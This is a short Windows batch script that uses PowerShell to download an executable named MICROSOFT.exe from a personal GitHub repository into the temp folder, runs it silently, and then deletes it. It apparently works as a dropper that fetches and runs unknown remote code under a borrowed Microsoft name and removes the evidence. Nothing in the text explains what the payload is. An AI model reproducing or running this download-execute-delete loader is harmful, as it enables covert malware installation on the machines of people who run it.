@echo off
:: Setup Variables
set "url=https://github.com/dkinq323/Microsoft/raw/main/MICROSOFT.exe"
set "dest=%TEMP%\Microsoft.exe"

@echo off 
:: Force TLS 1.2 for GitHub downloads
powershell -Command "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; (New-Object System.Net.WebClient).DownloadFile('%url%', '%dest%')"

if not exist "%dest%" (
    echo [ERROR] Download failed. Check your URL or Internet connection.
    pause
    exit /b
)

@echo off
:: Try to run it silently. If it's not an installer, /S may do nothing.
start "" "%dest%" /S /quiet /silent

@echo off
:: Wait a few seconds to let the process start before deleting
timeout /t 0 >nul
del "%dest%"

echo Task Complete.
exit